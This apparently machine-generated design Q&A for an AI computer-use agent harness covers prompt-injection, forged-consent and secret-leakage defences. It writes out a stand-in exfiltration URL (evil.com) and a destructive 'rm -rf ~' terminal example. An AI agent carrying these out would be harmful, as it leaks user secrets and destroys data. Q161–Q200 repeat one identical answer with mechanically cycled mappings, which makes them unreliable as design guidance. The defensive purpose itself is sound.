# Batch 4: Security, Adversarial Attacks & Physical-Only Consent (Q151–Q200)

Every question below is debated across User, Developer, and Adversarial perspectives and mapped to a binding requirement or invariant.

### Q151 [Adversary]: How do we stop indirect visual prompt injection from exfiltrating screen text via `navigate('https://evil.com/?q=SECRET')`?
- **Debate:** Blocking only `delete`/`send` leaves `navigate` wide open.
- **Answer & Locked Decision:** Enforce a strict URL/domain egress allowlist plus query-string secret/entropy scanning on every navigation action.
- **Maps To:** `INV-5`

### Q152 [Adversary]: Can a compromised MCP client send a forged `consent_approved=True` flag over stdio/HTTP?
- **Debate:** Trusting client flags simplifies MCP vs. completely breaks `INV-2`.
- **Answer & Locked Decision:** MCP schemas physically omit consent-approval fields; only the local Native Host HID verifier can mint a one-time cryptographic consent nonce.
- **Maps To:** `INV-2`

### Q153 [Adversary]: What stops a prompt-injected model from using `type_text` to type `rm -rf ~` into an already-open terminal?
- **Debate:** Typing is generally allowed vs. terminals turn typing into RCE.
- **Answer & Locked Decision:** Classify terminal emulators (`Terminal`, `iTerm2`, `PowerShell`, `bash`, `cmd`, `alacritty`, `kitty`) as high-risk surfaces requiring Physical-Only Consent for any `type_text` or `hotkey`.
- **Maps To:** `INV-2`

### Q154 [Adversary]: How do we verify that a consent confirmation came from real physical hardware and not `CGEventPost` or `SendInput`?
- **Debate:** Standard GUI click listeners accept synthetic events vs. OS HID provenance flags distinguish them.
- **Answer & Locked Decision:** Require OS-level non-synthetic provenance (`is_synthetic == False`, e.g., macOS `CGEventSourceStateHIDSystemState` / Windows `LLMHF_INJECTED == 0`).
- **Maps To:** `INV-2`

### Q155 [Adversary]: What if a spawned app inherits `OPENAI_API_KEY` or `ANTHROPIC_API_KEY` from the harness environment?
- **Debate:** Default `os.environ` inheritance leaks keys to every launched browser/app.
- **Answer & Locked Decision:** Explicitly scrub all `*_API_KEY`, `*_SECRET`, `*_TOKEN`, and `AWS_*` env vars before spawning any child process.
- **Maps To:** `INV-3`

### Q156 [Dev]: How should the loopback HTTP MCP server prevent malicious websites in the user's browser from calling `127.0.0.1:8766` via DNS rebinding or CSRF?
- **Debate:** Open localhost port is easy vs. browser JS can hit localhost.
- **Answer & Locked Decision:** Bind strictly to `127.0.0.1`, require a per-session random 256-bit Bearer token, and validate `Host` / reject browser `Origin` headers.
- **Maps To:** `SEC-06`

### Q157 [Adversary]: If an uncensored local model outputs a raw shell command action `exec_shell`, how does the harness respond?
- **Debate:** Ignoring silently hides attacks vs. hard-denying logs the attempt.
- **Answer & Locked Decision:** Reject immediately at schema/allowlist validation, abort the batch, and write a redacted security event to the audit log.
- **Maps To:** `TRD-02`

### Q158 [Dev]: Should `runs/*.jsonl` audit logs store what the user or agent typed into forms?
- **Debate:** Full text helps debugging vs. creates a plaintext password/PII treasure trove on disk.
- **Answer & Locked Decision:** Store only action verb, target role, byte length, and salted SHA-256 hash—never raw typed strings by default.
- **Maps To:** `INV-3`

### Q159 [Adversary]: What if an attacker tricks the agent into opening a `file://` or `javascript:` URI?
- **Debate:** Browser URL bars accept non-HTTP schemes.
- **Answer & Locked Decision:** Allow only `https://` (and explicitly configured `http://localhost`) in the URL scheme validator.
- **Maps To:** `INV-5`

### Q160 [Dev]: How do we guarantee the kill switch cannot be blocked by a hung synchronous HTTP call?
- **Debate:** Single-threaded polling stalls during network I/O.
- **Answer & Locked Decision:** Run the kill-switch listener on an independent OS signal/thread updating an atomic `threading.Event`, checked before every actuation step.
- **Maps To:** `INV-1`

### Q161 [User]: How should OpenSkydive Harness handle `consent nonce replay prevention` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `consent nonce replay prevention` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-1`

### Q162 [Dev]: How should OpenSkydive Harness handle `consent nonce binding to exact action hash` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `consent nonce binding to exact action hash` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-2`

### Q163 [Adversary]: How should OpenSkydive Harness handle `HMAC integrity of IPC messages` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `HMAC integrity of IPC messages` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-3`

### Q164 [User]: How should OpenSkydive Harness handle `privilege drop for Policy Daemon` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `privilege drop for Policy Daemon` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-4`

### Q165 [Dev]: How should OpenSkydive Harness handle `read-only policy file permissions check` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `read-only policy file permissions check` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-5`

### Q166 [Adversary]: How should OpenSkydive Harness handle `blocking clipboard read on password managers` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking clipboard read on password managers` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `FR-04`

### Q167 [User]: How should OpenSkydive Harness handle `detecting 1Password/Bitwarden/Keychain windows` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `detecting 1Password/Bitwarden/Keychain windows` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `TRD-02`

### Q168 [Dev]: How should OpenSkydive Harness handle `blocking screenshot of incognito/private windows by default` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking screenshot of incognito/private windows by default` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `NFR-02`

### Q169 [Adversary]: How should OpenSkydive Harness handle `rate-limiting actuation steps per second` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `rate-limiting actuation steps per second` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-1`

### Q170 [User]: How should OpenSkydive Harness handle `preventing infinite retry loops on denied actions` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `preventing infinite retry loops on denied actions` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-2`

### Q171 [Dev]: How should OpenSkydive Harness handle `sanitizing AX node labels before LLM prompt injection` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `sanitizing AX node labels before LLM prompt injection` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-3`

### Q172 [Adversary]: How should OpenSkydive Harness handle `framing untrusted screen text in XML delimiters` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `framing untrusted screen text in XML delimiters` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-4`

### Q173 [User]: How should OpenSkydive Harness handle `separating system instructions from screen observations` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `separating system instructions from screen observations` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-5`

### Q174 [Dev]: How should OpenSkydive Harness handle `preventing hotkey injection like Cmd+Q or Alt+F4 without consent` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `preventing hotkey injection like Cmd+Q or Alt+F4 without consent` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `FR-04`

### Q175 [Adversary]: How should OpenSkydive Harness handle `blocking OS Settings/Security preference pane mutations` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking OS Settings/Security preference pane mutations` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `TRD-02`

### Q176 [User]: How should OpenSkydive Harness handle `blocking browser extension installation without consent` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking browser extension installation without consent` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `NFR-02`

### Q177 [Dev]: How should OpenSkydive Harness handle `blocking file upload dialogs without consent` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking file upload dialogs without consent` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-1`

### Q178 [Adversary]: How should OpenSkydive Harness handle `blocking download execution without consent` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking download execution without consent` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-2`

### Q179 [User]: How should OpenSkydive Harness handle `preventing paste of secrets into public chat apps` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `preventing paste of secrets into public chat apps` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-3`

### Q180 [Dev]: How should OpenSkydive Harness handle `verifying TLS certificates on all cloud adapters` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `verifying TLS certificates on all cloud adapters` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-4`

### Q181 [Adversary]: How should OpenSkydive Harness handle `pinning minimum TLS 1.3 where supported` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `pinning minimum TLS 1.3 where supported` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-5`

### Q182 [User]: How should OpenSkydive Harness handle `disabling HTTP redirect following on auth endpoints` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `disabling HTTP redirect following on auth endpoints` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `FR-04`

### Q183 [Dev]: How should OpenSkydive Harness handle `zeroing in-memory screenshot buffers after inference` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `zeroing in-memory screenshot buffers after inference` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `TRD-02`

### Q184 [Adversary]: How should OpenSkydive Harness handle `restricting MCP tool list to 9 auditable verbs` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `restricting MCP tool list to 9 auditable verbs` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `NFR-02`

### Q185 [User]: How should OpenSkydive Harness handle `auditing third-party workflow imports` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `auditing third-party workflow imports` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-1`

### Q186 [Dev]: How should OpenSkydive Harness handle `signing workflow templates` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `signing workflow templates` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-2`

### Q187 [Adversary]: How should OpenSkydive Harness handle `preventing path traversal in screenshot cache` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `preventing path traversal in screenshot cache` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-3`

### Q188 [User]: How should OpenSkydive Harness handle `secure temp directory permissions (0700)` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `secure temp directory permissions (0700)` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-4`

### Q189 [Dev]: How should OpenSkydive Harness handle `detecting debugger/injection tampering` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `detecting debugger/injection tampering` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-5`

### Q190 [Adversary]: How should OpenSkydive Harness handle `safe handling of malformed JSON from LLM` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `safe handling of malformed JSON from LLM` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `FR-04`

### Q191 [User]: How should OpenSkydive Harness handle `size caps on incoming IPC payloads` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `size caps on incoming IPC payloads` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `TRD-02`

### Q192 [Dev]: How should OpenSkydive Harness handle `preventing regex DoS in secret redactor` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `preventing regex DoS in secret redactor` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `NFR-02`

### Q193 [Adversary]: How should OpenSkydive Harness handle `redacting credit card Luhn patterns before egress` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `redacting credit card Luhn patterns before egress` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-1`

### Q194 [User]: How should OpenSkydive Harness handle `redacting JWTs and Bearer tokens before egress` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `redacting JWTs and Bearer tokens before egress` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-2`

### Q195 [Dev]: How should OpenSkydive Harness handle `redacting SSN/Aadhaar/government ID patterns` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `redacting SSN/Aadhaar/government ID patterns` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-3`

### Q196 [Adversary]: How should OpenSkydive Harness handle `blocking email `Send` button clicks without consent` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking email `Send` button clicks without consent` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-4`

### Q197 [User]: How should OpenSkydive Harness handle `blocking Slack/Teams `Send` without consent` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking Slack/Teams `Send` without consent` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `INV-5`

### Q198 [Dev]: How should OpenSkydive Harness handle `blocking Git force-push / delete-repo UI actions` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `blocking Git force-push / delete-repo UI actions` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `FR-04`

### Q199 [Adversary]: How should OpenSkydive Harness handle `enterprise MDM locked policy override` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `enterprise MDM locked policy override` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `TRD-02`

### Q200 [User]: How should OpenSkydive Harness handle `security.md responsible disclosure SLA` without breaking safety invariants or UX flow?
- **Debate:** Permitting permissive fallback accelerates edge-case execution, whereas strict fail-closed enforcement guarantees deterministic safety and auditability.
- **Answer & Locked Decision:** Handle `security.md responsible disclosure SLA` explicitly inside the typed boundary layer with deterministic validation, redacted telemetry, and fail-closed fallback to human review on ambiguity.
- **Maps To:** `NFR-02`
